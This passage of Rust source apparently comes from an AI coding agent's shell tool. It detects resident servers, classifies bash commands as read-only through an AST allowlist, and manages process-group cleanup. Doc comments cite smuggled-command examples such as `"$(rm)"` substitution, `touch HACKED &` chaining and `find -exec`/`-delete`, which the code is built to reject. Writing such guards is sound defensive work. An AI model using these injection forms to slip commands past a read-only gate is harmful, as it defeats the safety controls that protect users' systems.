                .any(|f| w.eq_ignore_ascii_case(f));
            i += if takes_value && !glued { 2 } else { 1 };
            continue;
        }
        return Some(w);
    }
    None
}

/// `-p`/`-i` are interactive only on the subcommands that pick hunks or open a TUI.
fn git_args_are_interactive(args: &[String]) -> bool {
    let Some(sub) = git_invocation_subcommand(args) else {
        return false;
    };
    let patch_picks_hunks = matches!(
        sub,
        "add" | "checkout" | "restore" | "reset" | "stash" | "commit"
    );
    let dash_i_is_tui = matches!(sub, "add" | "rebase" | "clean" | "commit");
    args.iter().any(|a| {
        let w = arg_word(a);
        match w {
            "-p" | "--patch" => patch_picks_hunks,
            "-i" | "--interactive" => dash_i_is_tui,
            _ => false,
        }
    })
}

/// Non-flag argv words. Skips `-x`, `--foo`, and cargo toolchains (`+nightly`).
fn non_flag_words(args: &[String]) -> Vec<&str> {
    args.iter()
        .map(|s| arg_word(s))
        .filter(|a| !a.is_empty() && !a.starts_with('-') && !a.starts_with('+'))
        .collect()
}

fn is_dev_server_script(name: &str) -> bool {
    matches!(
        name,
        "dev" | "start" | "serve" | "watch" | "preview" | "develop"
    ) || name.starts_with("dev:")
        || name.ends_with(":dev")
        || name.contains("watch")
}

const RESIDENT_BINS: &[&str] = &[
    "uvicorn",
    "gunicorn",
    "hypercorn",
    "daphne",
    "nginx",
    "caddy",
    "haproxy",
    "httpd",
    "apache2",
    "openresty",
    "frps",
    "frpc",
    "ngrok",
    "cloudflared",
];

fn has_detach_flag(args: &[String]) -> bool {
    args.iter()
        .any(|a| matches!(arg_word(a), "-d" | "--detach" | "--detached"))
}

fn invocation_is_resident(inv: &BashInvocation) -> bool {
    let bin = command_basename(&inv.command);
    if RESIDENT_BINS.contains(&bin.as_str()) {
        return true;
    }
    match bin.as_str() {
        "python" | "python3" | "py" => inv.arguments.windows(2).any(|w| {
            arg_word(&w[0]) == "-m"
                && matches!(
                    arg_word(&w[1]),
                    "http.server" | "uvicorn" | "gunicorn" | "hypercorn" | "daphne"
                )
        }),
        "npm" | "pnpm" | "yarn" | "bun" => {
            let words = non_flag_words(&inv.arguments);
            if words.first().copied() == Some("start") {
                return true;
            }
            if let Some(i) = words
                .iter()
                .position(|w| matches!(*w, "run" | "run-script"))
            {
                return is_dev_server_script(words.get(i + 1).copied().unwrap_or(""));
            }
            words.first().is_some_and(|w| is_dev_server_script(w))
        }
        "vite" => non_flag_words(&inv.arguments).first().copied() != Some("build"),
        "docker" | "podman" => {
            if has_detach_flag(&inv.arguments) {
                return false;
            }
            let words = non_flag_words(&inv.arguments);
            let cmd = if words.first().copied() == Some("compose") {
                words.get(1).copied()
            } else {
                words.first().copied()
            };
            matches!(cmd, Some("up" | "run"))
        }
        "docker-compose" => {
            !has_detach_flag(&inv.arguments)
                && matches!(
                    non_flag_words(&inv.arguments).first().copied(),
                    Some("up" | "run")
                )
        }
        "php" => inv.arguments.iter().any(|a| arg_word(a) == "-S"),
        _ => false,
    }
}

/// Foreground servers / watchers that must not occupy the bash tool.
pub(crate) fn looks_like_resident_service(command: &str) -> bool {
    if let Some(invs) = bash_invocations(command) {
        return invs.iter().any(invocation_is_resident);
    }
    command
        .split_whitespace()
        .any(|tok| RESIDENT_BINS.contains(&command_basename(tok).as_str()))
}

fn effective_promote_secs() -> u64 {
    #[cfg(test)]
    if let Some(over) = TEST_PROMOTE_SECS.with(|c| c.get()) {
        return over;
    }
    command_wakeup_ladder_secs()[0].max(1)
}

#[cfg(test)]
thread_local! {
    static TEST_PROMOTE_SECS: std::cell::Cell<Option<u64>> =
        std::cell::Cell::new(None);
    static TEST_SILENT_HEARTBEAT_MS: std::cell::Cell<Option<u64>> =
        std::cell::Cell::new(None);
    static TEST_MAX_TIMEOUT_SECS: std::cell::Cell<Option<u64>> =
        std::cell::Cell::new(None);
}

/// Interval between zero-output liveness ticks (test override: milliseconds).
fn silent_run_heartbeat() -> Duration {
    #[cfg(test)]
    if let Some(ms) = TEST_SILENT_HEARTBEAT_MS.with(|c| c.get()) {
        return Duration::from_millis(ms.max(1));
    }
    SILENT_RUN_HEARTBEAT
}

#[cfg(test)]
struct TestHeartbeatGuard {
    prev: Option<u64>,
}

#[cfg(test)]
impl TestHeartbeatGuard {
    fn set_ms(ms: u64) -> Self {
        let prev = TEST_SILENT_HEARTBEAT_MS.with(|c| {
            let previous = c.get();
            c.set(Some(ms));
            previous
        });
        Self { prev }
    }
}

#[cfg(test)]
impl Drop for TestHeartbeatGuard {
    fn drop(&mut self) {
        TEST_SILENT_HEARTBEAT_MS.with(|c| c.set(self.prev));
    }
}

#[cfg(test)]
struct TestPromoteGuard {
    prev: Option<u64>,
}

#[cfg(test)]
impl TestPromoteGuard {
    fn set(secs: u64) -> Self {
        let prev = TEST_PROMOTE_SECS.with(|c| {
            let p = c.get();
            c.set(Some(secs));
            p
        });
        Self { prev }
    }
}

#[cfg(test)]
impl Drop for TestPromoteGuard {
    fn drop(&mut self) {
        TEST_PROMOTE_SECS.with(|c| c.set(self.prev));
    }
}

#[cfg(test)]
fn test_max_timeout_secs() -> Option<u64> {
    TEST_MAX_TIMEOUT_SECS.with(|c| c.get())
}

#[cfg(test)]
struct TestMaxTimeoutGuard {
    prev: Option<u64>,
}

#[cfg(test)]
impl TestMaxTimeoutGuard {
    fn set(secs: u64) -> Self {
        let prev = TEST_MAX_TIMEOUT_SECS.with(|c| {
            let p = c.get();
            c.set(Some(secs));
            p
        });
        Self { prev }
    }
}

#[cfg(test)]
impl Drop for TestMaxTimeoutGuard {
    fn drop(&mut self) {
        TEST_MAX_TIMEOUT_SECS.with(|c| c.set(self.prev));
    }
}

/// Whether `command` is PROVABLY read-only, so it may run CONCURRENTLY without a
/// sandbox. AST-based (tree-sitter-bash): only a fixed set of STRUCTURAL node kinds is
/// allowed; any other NAMED kind (command substitution, subshell, expansion, …) means
/// "cannot prove read-only" → false. Each `command` node's first word must be in
/// [`READ_ONLY_BASH_ALLOWLIST`] (with the `find` write/exec carve-out); every redirect
/// must target `/dev/null` or be an fd-dup. Fail CLOSED: parse failure / ERROR node /
/// unknown named kind / non-discard redirect → false.
///
/// **Backgrounding (`&`):** a bare `&` (background/async operator) is an ANONYMOUS
/// token in the tree-sitter-bash grammar — it is NOT a named node and therefore does
/// NOT trigger the unknown-named-kind rejection. A backgrounded command chain is
/// read-only iff EVERY command in it is allowlisted, exactly like `&&` / `;` / `|`.
/// For example `grep x PWN & grep y PWN` → true (both greps allowlisted), while
/// `touch HACKED & grep x PWN` → false (touch is not allowlisted).
///
/// A false negative only costs parallelism; a false positive would let a
/// side-effecting command run concurrently — so the bar is "provably safe".
///
/// The AST subsumes the old hand-rolled string classifier: quoted metacharacters are
/// DATA, not operators (`grep 'a\|b'` → true), `cd && grep` parses as a `list` of two
/// allowlisted commands (true, no `cd`-prefix hack), and — load-bearing — a
/// single-quoted `'$(rm)'` stays a `raw_string` (SAFE literal) while a double-quoted
/// `"$(rm)"` contains a `command_substitution` child that the walk rejects.
pub(crate) fn is_read_only_bash(command: &str) -> bool {
    let cmd = command.trim();
    if cmd.is_empty() {
        return false;
    }
    let tree = match parse_bash(cmd) {
        Some(t) => t,
        None => return false,
    };
    let root = tree.root_node();
    if root.has_error() {
        return false; // partial / ambiguous parse → fail closed
    }
    // Structural node kinds a read-only command may contain — CONFIRMED against
    // tree-sitter-bash 0.25.1 by the `probe_bash_node_kinds` test. Danger-only kinds
    // (command_substitution — covers `$()` AND backtick; subshell — `(...)`;
    // simple_expansion / variable_name — `$HOME`) are DELIBERATELY absent: hitting any
    // of them fails the walk. `string` IS allowed (a double-quoted literal is safe),
    // but a double-quoted `"$(...)"` nests a `command_substitution` CHILD → still
    // rejected; a single-quoted `'$(...)'` is a leaf `raw_string` → safe.
    const ALLOWED_KINDS: &[&str] = &[
        "program",
        "list",
        "pipeline",
        "command",
        "command_name",
        "word",
        "raw_string",
        "string",
        "string_content",
        "concatenation",
        "number",
        // redirect wrapper + parts — the TARGET is validated in `redirect_is_readonly`:
        "redirected_statement",
        "file_redirect",
        "file_descriptor",
    ];
    let src = cmd.as_bytes();
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        let kind = node.kind();
        // Anonymous tokens (`&&`, `|`, `;`, `>`, `"`, `'`, …) are `!is_named()` — their
        // named parent gates them, so they are not checked here. Any UNKNOWN named kind
        // is a construct we cannot prove read-only → fail closed.
        if node.is_named() && !ALLOWED_KINDS.contains(&kind) {
            return false;
        }
        if kind == "command" && !command_first_word_allowed(node, src) {
            return false;
        }
        if kind == "file_redirect" && !redirect_is_readonly(node, src) {
            return false;
        }
        for i in 0..node.child_count() as u32 {
            stack.push(node.child(i).unwrap());
        }
    }
    true
}

/// The first word (`command_name`) of a `command` node must be in the read-only
/// allowlist; a `find` command must not carry write/exec actions.
fn command_first_word_allowed(command_node: tree_sitter::Node, src: &[u8]) -> bool {
    // `command_name` is the first child of a `command`; its text is the invoked program.
    let mut name: Option<&str> = None;
    for i in 0..command_node.child_count() as u32 {
        let c = command_node.child(i).unwrap();
        if c.kind() == "command_name" {
            name = c.utf8_text(src).ok();
            break;
        }
    }
    let first = match name {
        Some(n) => n,
        None => return false, // no command name (e.g. a bare assignment) → not read-only
    };
    if !READ_ONLY_BASH_ALLOWLIST.contains(&first) {
        return false;
    }
    // `find` carve-out: pure traversal is read-only, but `-delete` / `-exec` / `-ok` /
    // `-fprint*` / `-fls` mutate or run arbitrary programs. Scan the command's argv text.
    if first == "find" {
        let text = command_node.utf8_text(src).unwrap_or("");
        if text.contains("-delete")
            || text.contains("-exec")
            || text.contains("-ok")
            || text.contains("-fprint")
            || text.contains("-fls")
        {
            return false;
        }
    }
    true
}

/// A `file_redirect` is read-only iff its target is exactly `/dev/null` or an fd-dup
/// (`>&1`, `2>&1`, `>&-`). Any other target writes a real file → not read-only.
///
/// ## Numeric target discrimination
///
/// A numeric target (`number` node in tree-sitter-bash) is ambiguous:
/// - `2>&1`  → fd-dup: the `1` is a file DESCRIPTOR, not a filename.  SAFE.
/// - `> 9`   → plain redirect: the `9` is a real filename.  WRITES A FILE.
///
/// The discriminator is the redirect operator text: an fd-dup form contains `>&` or
/// `<&` (e.g. `>&`, `2>&`, `<&`); a plain write form does not.  We obtain the full
/// redirect node text and check for those substrings.
///
/// ## Other forms
/// - `word`/`raw_string`/`string`/`concatenation` target → must be exactly `/dev/null`,
///   regardless of the operator direction.  This is **conservative/fail-closed**: a
///   non-`/dev/null` word target of ANY redirect — output (`> file`, `>> file`) OR input
///   (`< file`) — is rejected.  Only `/dev/null` and fd-dups pass.  `cat <file` is
///   therefore rejected (the word `file` ≠ `/dev/null`), even though reading a file via
///   input redirect does not write anything; we prefer false-negatives over false-positives.
/// - `>&out.txt` → target is a `word` (not `/dev/null`) → rejected.  Correct: writes a file.
/// - `&>/dev/null` → target is a `word` `/dev/null`; operator `&>` has no `>&` → word arm
///   accepts it.  Correct: discard-all redirect.
fn redirect_is_readonly(redirect_node: tree_sitter::Node, src: &[u8]) -> bool {
    let redir_text = redirect_node.utf8_text(src).unwrap_or("");
    // A PURE input redirect (`< f`, `3< f`) only READS the file — harmless for
    // concurrency. `<>` (read-write, has `>`) and `<&N` (fd-dup, has `&`) are NOT
    // pure input and fall through to the normal checks. Heredoc/herestring are
    // separate node kinds rejected upstream.
    let is_input_read =
        redir_text.contains('<') && !redir_text.contains('>') && !redir_text.contains('&');
    if is_input_read {
        return true;
    }
    // Detect fd-dup form by inspecting the raw redirect text.  An fd-dup (`>&N`, `2>&1`,
    // `<&N`, `>&-`) contains `>&` or `<&`; a plain write (`>`, `>>`, `2>`, `&>`) does not.
    let is_fd_dup = redir_text.contains(">&") || redir_text.contains("<&");

    for i in 0..redirect_node.child_count() as u32 {
        let c = redirect_node.child(i).unwrap();
        match c.kind() {
            // A file target: must be exactly /dev/null (word/quoted/concatenated).
            "word" | "raw_string" | "string" | "concatenation" => {
                let target = c.utf8_text(src).unwrap_or("");
                if target != "/dev/null" {
                    return false; // writes a real file (out.txt, /dev/nullX, >&file, …)
                }
            }
            // A numeric target: safe ONLY as an fd-dup (`2>&1`); a plain `> 9` writes file "9".
            "number" => {
                if !is_fd_dup {
                    return false;
                }
            }
            _ => {}
        }
    }
    true
}

/// A `tokio::process::Child` whose whole process group is cleaned up on Drop
/// and via explicit `terminate()`. `setsid()` in `pre_exec` makes the child a
/// pgroup leader (pgid == pid); killing the pgroup catches grandchildren the
/// direct-child `kill_on_drop` misses (cargo, ssh, dev servers). The wrapper's
/// `Drop` issues a final SIGKILL to the pgroup on cancel; `terminate()` does a
/// graceful SIGTERM → grace → SIGKILL for the timeout/idle paths where we can
/// await. Idempotent: a Drop after `terminate()` issues a second SIGKILL to a
/// pgroup that's already empty. `killpg` returns ESRCH which we ignore.
/// A `terminated` flag short-circuits the Drop signal to avoid the
/// tiny PID-reuse window between `wait()` reaping the leader and Drop.
#[cfg(not(target_os = "windows"))]
struct PgroupChild {
    child: tokio::process::Child,
    pgid: i32,
    terminated: bool,
}

#[cfg(not(target_os = "windows"))]
impl PgroupChild {
    fn new(child: tokio::process::Child) -> Self {
        // setsid() in pre_exec makes the child its own pgroup leader,
        // so pgid == pid. id() is Some() until try_wait()/wait() reaps,
        // and we always read it pre-reap.
        let pgid = child
            .id()
            .expect("PgroupChild::new called after the child was reaped") as i32;
        Self {
            child,
            pgid,
            terminated: false,
        }
    }

    /// Flag the pgroup as already reaped so `Drop` skips its final SIGKILL.
    /// Used from the detached driver, where the store's only reader is `Drop`.
    fn mark_terminated(&mut self) {
        self.terminated = true;
    }

    /// Graceful pgroup shutdown: SIGTERM → 200ms grace → SIGKILL → reap.
    /// Call from explicit cleanup paths (timeout/idle) where we can await.
    async fn terminate(&mut self) {
        unsafe {
            killpg(self.pgid, SIGTERM);
        }
        // 200ms is empirically: long enough for well-behaved servers
        // (uvicorn, vite, cargo-watch) to release ports and flush logs,
        // short enough that Ctrl-C still feels instant.
        tokio::time::sleep(Duration::from_millis(200)).await;
        unsafe {
            killpg(self.pgid, SIGKILL);
        }
        // Reap the bash leader so its zombie doesn't linger.
        let _ = self.child.wait().await;
        self.terminated = true;
    }
}

#[cfg(not(target_os = "windows"))]
impl std::ops::Deref for PgroupChild {
    type Target = tokio::process::Child;
    fn deref(&self) -> &Self::Target {
        &self.child
    }
}

#[cfg(not(target_os = "windows"))]
impl std::ops::DerefMut for PgroupChild {
    fn deref_mut(&mut self) -> &mut Self::Target {
        &mut self.child
    }
}

#[cfg(not(target_os = "windows"))]
impl Drop for PgroupChild {
    fn drop(&mut self) {
        // Skip if terminate() already ran: the pgroup is empty and the
        // pid we hold may now belong to an unrelated process (PID reuse
        // window between wait() reaping the leader and Drop running).
        if self.terminated {
            return;
        }
        unsafe {
            killpg(self.pgid, SIGKILL);
        }
        // The wrapped Child has kill_on_drop=true, so its own Drop will
        // SIGKILL the direct PID and reap. We just covered grandchildren.
    }
}

#[cfg(not(target_os = "windows"))]
extern "C" {
    fn killpg(pgid: i32, sig: i32) -> i32;
}

// Standard POSIX signal numbers — identical on Linux, macOS, BSD.
#[cfg(not(target_os = "windows"))]
const SIGTERM: i32 = 15;
#[cfg(not(target_os = "windows"))]
const SIGKILL: i32 = 9;

/// Result of running a shell command, decoupled from tool-result framing.
/// `bash_execute` (model-invoked Bash tool) and `handle_local_shell`
/// (user-invoked `!` mode) both build on this.
pub struct ShellOutcome {
    pub stdout: String,
    pub stderr: String,
    pub exit: ShellExit,
    pub elapsed_secs: f64,
}

/// How the child process ended. Mirrors the three branches the old
/// `bash_execute` match handled: clean exit, idle-kill, hard-timeout-kill.
pub enum ShellExit {
    /// Process exited on its own. `success` is `status.success()`,
    /// `code` is the numeric exit code (None = terminated by signal).
    Exited { success: bool, code: Option<i32> },
    /// Readers hit EOF/idle but the child never reaped — killed as stuck.
    KilledIdle,
    /// Hard wall-clock timeout — killed.
    KilledTimeout,
}

/// Capabilities-owned shell runner used by the current coding stack. Core still has a separate
/// implementation for its remaining tool consumers; consolidate that copy only when those
/// consumers migrate. This implementation reuses capabilities' own `sanitize_terminal_output`,
/// a deliberate superset of core's: it additionally strips DCS/SOS/PM/APC + 8-bit C1
/// introducers, so `!cmd` output is cleaner.
///
/// Spawn `command` in `wd`, stream output via `chunk_cb`, return raw outcome.
/// No ToolResult framing, no git snapshot, no error-signature tracking —
/// those stay in the tool layer. `chunk_cb` receives stdout chunks verbatim
/// and stderr chunks prefixed with `[stderr] `.
pub async fn run_shell(
    command: &str,
    wd: &std::path::Path,
    timeout_secs: u64,
    chunk_cb: impl Fn(&str),
) -> ShellOutcome {
    let start_instant = Instant::now();

    // Platform-aware shell: cmd.exe on Windows, bash on Unix
    #[cfg(target_os = "windows")]
    let mut child = {
        let mut cmd = Command::new("cmd.exe");
        cmd.arg("/D").arg("/C");
        cmd.as_std_mut().raw_arg(command);
        cmd.current_dir(wd)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            // kill_on_drop covers the direct cmd.exe PID on `tokio::select!`
            // cancel / hard timeout. The descendant tree is reaped by the Job
            // Object assigned below (see `job_guard`).
            .kill_on_drop(true);
        crate::process_utils::suppress_console_window(&mut cmd);
        match cmd.spawn() {
            Ok(c) => c,
            Err(e) => {
                return ShellOutcome {
                    stdout: String::new(),
                    stderr: format!("failed to spawn: {e}"),
                    exit: ShellExit::Exited {
                        success: false,
                        code: None,
                    },
                    elapsed_secs: start_instant.elapsed().as_secs_f64(),
                };
            }
        }
    };

    #[cfg(not(target_os = "windows"))]
    let mut child = {
        #[cfg(not(target_env = "ohos"))]
        let shell = detect_unix_shell();
        #[cfg(target_env = "ohos")]
        let shell = "sh";
        let mut cmd = Command::new(shell);
        configure_posix_shell_command(&mut cmd, shell, command);
        cmd.current_dir(wd)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            // kill_on_drop ensures bash itself dies if the tool future is
            // dropped mid-flight. PgroupChild::Drop below extends that
            // to bash's whole process group (cargo / ssh / dev-server
            // grandchildren that setsid() detached from us).
            .kill_on_drop(true);
        crate::process_utils::apply_utf8_locale_env(&mut cmd);
        crate::process_utils::apply_enriched_path_env(&mut cmd);
        crate::process_utils::apply_noninteractive_cli_env(&mut cmd);
        // Detach child from the controlling terminal so neither it nor any
        // grandchild (ssh, git credential helpers, server-side hook output
        // rendered by git) can write directly to /dev/tty.  Without this,
        // programs that open /dev/tty bypass our piped stdout/stderr and
        // scribble ANSI escape sequences onto the TUI — producing artifacts
        // like the [PASSED] box from JeikCode push hooks.
        unsafe {
            cmd.pre_exec(|| {
                // SAFETY(pre_exec): runs in the forked child before exec —
                // async-signal-safe libc ONLY. No allocation, locks, panics, or
                // non-reentrant calls, or the child can deadlock.
                // setsid()/open()/close()/ioctl() below are async-signal-safe.
                extern "C" {
                    fn setsid() -> i32;
                    fn open(path: *const i8, oflag: i32, ...) -> i32;
                    fn close(fd: i32) -> i32;
                    fn ioctl(fd: i32, request: u64, ...) -> i32;
                    fn nice(inc: i32) -> i32;
                }
                setsid();
                nice(10);
                #[cfg(target_os = "linux")]
                {
                    extern "C" {
                        fn syscall(num: i64, ...) -> i64;
                    }
                    #[cfg(target_arch = "x86_64")]
                    const NR_IOPRIO_SET: i64 = 251;
                    #[cfg(target_arch = "aarch64")]
                    const NR_IOPRIO_SET: i64 = 30;
                    #[cfg(any(target_arch = "x86_64", target_arch = "aarch64"))]
                    syscall(NR_IOPRIO_SET, 1, 0, (2 << 13) | 7);
                }
                #[cfg(target_os = "macos")]
                {
                    extern "C" {
                        fn setiopolicy_np(iotype: i32, scope: i32, policy: i32) -> i32;
                    }
                    // macOS Darwin I/O 策略：IOPOL_TYPE_DISK = 0, IOPOL_SCOPE_PROCESS = 0, IOPOL_THROTTLE = 3
                    setiopolicy_np(0, 0, 3);
                }
                const O_RDWR: i32 = 2;
                #[cfg(target_os = "macos")]
                const TIOCNOTTY: u64 = 0x20007471;
                #[cfg(not(target_os = "macos"))]
                const TIOCNOTTY: u64 = 0x5422;
                let tty_fd = open(b"/dev/tty\0".as_ptr() as *const i8, O_RDWR);
                if tty_fd >= 0 {
                    ioctl(tty_fd, TIOCNOTTY);
                    close(tty_fd);
                }
                Ok(())
            });
        }
        // Wrap the spawned child so pgroup cleanup runs on Drop (cancel)
        // and via the explicit terminate() calls below (timeout/idle).
        match cmd.spawn() {
            Ok(c) => PgroupChild::new(c),
            Err(e) => {
                return ShellOutcome {
                    stdout: String::new(),
                    stderr: format!("failed to spawn: {e}"),
                    exit: ShellExit::Exited {
                        success: false,
                        code: None,
                    },
                    elapsed_secs: start_instant.elapsed().as_secs_f64(),
                };
            }
        }
    };

    // Windows: put the shell tree under a kill-on-close Job Object so the
    // idle/timeout kill (and jeikcode's own exit) reaps grandchildren
    // (mvn → java, pipeline sub-shells, busybox applets) instead of orphaning
    // them. Unix already reaps the pgroup via `PgroupChild::terminate` below.
    // Held until this fn returns; `None` degrades to the direct-child kill.
    #[cfg(target_os = "windows")]
    let job_guard = crate::process_utils::assign_child_to_kill_on_close_job(&child);
    // Fallback root for `taskkill /T` when the Job Object couldn't be set up.
    #[cfg(target_os = "windows")]
    let child_pid = child.id();

    let mut stdout = child.stdout.take().unwrap();
    let mut stderr = child.stderr.take().unwrap();
    let mut stdout_buf = Vec::new();
    let mut stderr_buf = Vec::new();

    let timeout_secs = timeout_secs.min(command_max_timeout_secs()).max(1);
    let _ = &command;
    let idle_timeout = Duration::from_secs(timeout_secs);
    let has_any_output = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let has_out_1 = has_any_output.clone();
    let has_out_2 = has_any_output.clone();
    let chunk_cb = &chunk_cb;
    let mut stdout_decode_pending = Vec::new();
    let mut stderr_decode_pending = Vec::new();

    let result = tokio::time::timeout(Duration::from_secs(timeout_secs), async {
        let (_, _) = tokio::join!(
            async {
                let mut buf = vec![0u8; 65536];
                loop {
                    match tokio::time::timeout(idle_timeout, stdout.read(&mut buf)).await {
                        Ok(Ok(0)) => break,
                        Ok(Ok(n)) => {
                            stdout_buf.extend_from_slice(&buf[..n]);
                            has_out_1.store(true, std::sync::atomic::Ordering::Relaxed);
                            if let Some(chunk) =
                                decode_stream_chunk(&mut stdout_decode_pending, &buf[..n], false)
                            {
                                chunk_cb(&sanitize_terminal_output(&chunk));
                            }
                        }
                        Ok(Err(_)) => break,
                        Err(_) => {
                            if has_out_1.load(std::sync::atomic::Ordering::Relaxed) {
                                break;
                            }
                        }
                    }
                }
            },
            async {
                let mut buf = vec![0u8; 65536];
                loop {
                    match tokio::time::timeout(idle_timeout, stderr.read(&mut buf)).await {
                        Ok(Ok(0)) => break,
                        Ok(Ok(n)) => {
                            stderr_buf.extend_from_slice(&buf[..n]);
                            has_out_2.store(true, std::sync::atomic::Ordering::Relaxed);
                            if let Some(chunk) =
                                decode_stream_chunk(&mut stderr_decode_pending, &buf[..n], false)
                            {
                                chunk_cb(&format!("[stderr] {}", sanitize_terminal_output(&chunk)));
                            }
                        }
                        Ok(Err(_)) => break,
                        Err(_) => {
                            if has_out_2.load(std::sync::atomic::Ordering::Relaxed) {
                                break;
                            }
                        }
                    }
                }
            }
        );

        match child.try_wait() {
            Ok(Some(status)) => Some((status.success(), status.code())),
            _ => match tokio::time::timeout(Duration::from_millis(100), child.wait()).await {
                Ok(Ok(status)) => Some((status.success(), status.code())),
                _ => None,
            },
        }
    })
    .await;

    // Flush undecoded tails even when the hard timeout cancelled the reader futures.
    if let Some(chunk) = decode_stream_chunk(&mut stdout_decode_pending, &[], true) {
        chunk_cb(&sanitize_terminal_output(&chunk));
    }
    if let Some(chunk) = decode_stream_chunk(&mut stderr_decode_pending, &[], true) {
        chunk_cb(&format!("[stderr] {}", sanitize_terminal_output(&chunk)));
    }

    let stdout_str = decode_mixed_span(&stdout_buf);
    let stderr_str = decode_mixed_span(&stderr_buf);
    let elapsed_secs = start_instant.elapsed().as_secs_f64();

    let exit = match result {
        Ok(Some((success, code))) => ShellExit::Exited { success, code },
        Ok(None) => {
            // Readers hit idle/EOF but the child never reaped — kill it.
            // terminate() on Unix walks the pgroup (SIGTERM → 200ms → SIGKILL);
            // Windows terminates the Job Object tree (else `taskkill /T`), then
            // reaps the direct child.
            #[cfg(not(target_os = "windows"))]
            child.terminate().await;
            #[cfg(target_os = "windows")]
            {
                crate::process_utils::kill_windows_tree(&job_guard, child_pid);
                let _ = child.kill().await;
            }
            ShellExit::KilledIdle
        }
        Err(_) => {
            // Hard wall-clock timeout — same tree-aware kill as idle.
            #[cfg(not(target_os = "windows"))]
            child.terminate().await;
            #[cfg(target_os = "windows")]
            {
                crate::process_utils::kill_windows_tree(&job_guard, child_pid);
                let _ = child.kill().await;
            }
            ShellExit::KilledTimeout
        }
    };

    if matches!(exit, ShellExit::Exited { .. }) {
        #[cfg(target_os = "windows")]
        if let Some(job) = job_guard.as_ref() {
            job.terminate_background_helpers();
            job.disarm_kill_on_close();
        }
    }
    ShellOutcome {
        stdout: stdout_str,
        stderr: stderr_str,
        exit,
        elapsed_secs,
    }
}

#[cfg(all(test, unix))]
#[test]
fn apply_askpass_env_sets_sudo_ssh_vars() {
    use crate::askpass::server::AskpassEnv;
    let env = AskpassEnv {
        sock_path: "/run/x.sock".into(),
        token: "tok".into(),
        askpass_script: "/run/askpass.sh".into(),
    };
    let mut cmd = tokio::process::Command::new("bash");
    apply_askpass_env(&mut cmd, &env);
    // std Command exposes get_envs(): assert the 5 vars are present with expected values.
    let got: std::collections::HashMap<_, _> = cmd
        .as_std()
        .get_envs()
        .filter_map(|(k, v)| Some((k.to_str()?.to_string(), v?.to_str()?.to_string())))
        .collect();
    assert_eq!(
        got.get("SUDO_ASKPASS").map(String::as_str),
        Some("/run/askpass.sh")
    );
    assert_eq!(
        got.get("SSH_ASKPASS").map(String::as_str),
        Some("/run/askpass.sh")
    );
    assert_eq!(
        got.get("SSH_ASKPASS_REQUIRE").map(String::as_str),
        Some("force")
    );
    assert_eq!(
        got.get("JEIKCODE_ASKPASS_SOCK").map(String::as_str),
        Some("/run/x.sock")
    );
    assert_eq!(
        got.get("JEIKCODE_ASKPASS_TOKEN").map(String::as_str),
        Some("tok")
    );
}

#[cfg(test)]
mod tests {
    use super::*;
    use jeikcode_kernel::tool::ToolContext;

    fn layered_items(raw: &str, bash: Option<&std::path::Path>) -> Vec<String> {
        build_layered_windows_path(raw, bash)
            .split(';')
            .filter(|s| !s.is_empty())
            .map(str::to_string)
            .collect()
    }

    #[test]
    fn build_layered_windows_path_pins_git_bin_and_keeps_post_system32_order() {
        let raw = r"C:\Windows\system32;C:\Windows\SysWOW64;C:\Windows\System32\Wbem;C:\Windows\System32\WindowsPowerShell\v1.0;C:\Windows\System32\OpenSSH;C:\Program Files\Git\cmd;C:\Users\me\AppData\Local\Microsoft\WindowsApps;C:\Users\me\.cargo\bin;C:\Python312";
        let bash = std::path::Path::new(r"D:\FakeGit\bin\bash.exe");
        let items = layered_items(raw, Some(bash));
        assert_eq!(
            items,
            vec![
                r"D:\FakeGit\bin",
                r"D:\FakeGit\usr\bin",
                r"C:\Windows\system32",
                r"C:\Windows\SysWOW64",
                r"C:\Windows\System32\Wbem",
                r"C:\Windows\System32\WindowsPowerShell\v1.0",
                r"C:\Windows\System32\OpenSSH",
                r"C:\Program Files\Git\cmd",
                r"C:\Users\me\AppData\Local\Microsoft\WindowsApps",
                r"C:\Users\me\.cargo\bin",
                r"C:\Python312",
            ]
        );
    }

    #[test]
    fn build_layered_windows_path_puts_msvc_before_usr_bin_and_keeps_openssh() {
        let msvc = r"C:\Program Files (x86)\Microsoft Visual Studio\2022\VC\Tools\MSVC\14.38.33130\bin\Hostx64\x64";
        let raw = format!(
            r"C:\Python312;C:\Windows\System32\OpenSSH;{msvc};C:\Windows\system32;C:\Users\User\.cargo\bin;C:\Windows"
        );
        let bash = std::path::Path::new(r"D:\FakeGit\bin\bash.exe");
        let items = layered_items(&raw, Some(bash));
        assert_eq!(
            items,
            vec![
                r"D:\FakeGit\bin",
                r"C:\Python312",
                r"C:\Windows\System32\OpenSSH",
                msvc,
                r"D:\FakeGit\usr\bin",
                r"C:\Windows\system32",
                r"C:\Users\User\.cargo\bin",
                r"C:\Windows",
            ]
        );
    }

    #[test]
    fn format_streams_deduplicates_trailing_exit_code_marker() {
        // 避免底层输出或嵌套包装已带 `[exit code N]` 时重复追加同一退出码行
        let with_marker = format_streams(
            b"error[E0308]: mismatched types\n[exit code 101]\n",
            b"",
            Some((false, Some(101))),
            false,
        );
        assert_eq!(with_marker.matches("[exit code 101]").count(), 1);

        let without_marker = format_streams(
            b"error[E0308]: mismatched types\n",
            b"",
            Some((false, Some(101))),
            false,
        );
        assert_eq!(without_marker.matches("[exit code 101]").count(), 1);
        assert!(without_marker.ends_with("[exit code 101]"));
    }

    #[test]
    fn build_layered_windows_path_normalizes_msys_paths_with_semicolons() {
        let raw = "/c/Windows/system32:/usr/bin:/mingw64/bin:/c/Users/User/.cargo/bin";
        let bash = std::path::Path::new(r"D:\FakeGit\bin\bash.exe");
        let items = layered_items(raw, Some(bash));
        assert_eq!(
            items,
            vec![
                r"D:\FakeGit\bin",
                r"D:\FakeGit\usr\bin",
                r"D:\FakeGit\mingw64\bin",
                r"C:\Windows\system32",
                r"C:\Users\User\.cargo\bin",
            ]
        );
        let joined = items.join(";");
        assert_eq!(joined, build_layered_windows_path(raw, Some(bash)));
        assert!(
            !joined.contains(":/"),
            "PATH entries must be separated by ';', got {joined}"
        );
    }

    #[test]
    fn build_layered_windows_path_does_not_split_drive_letters_or_prepend_usr_bin() {
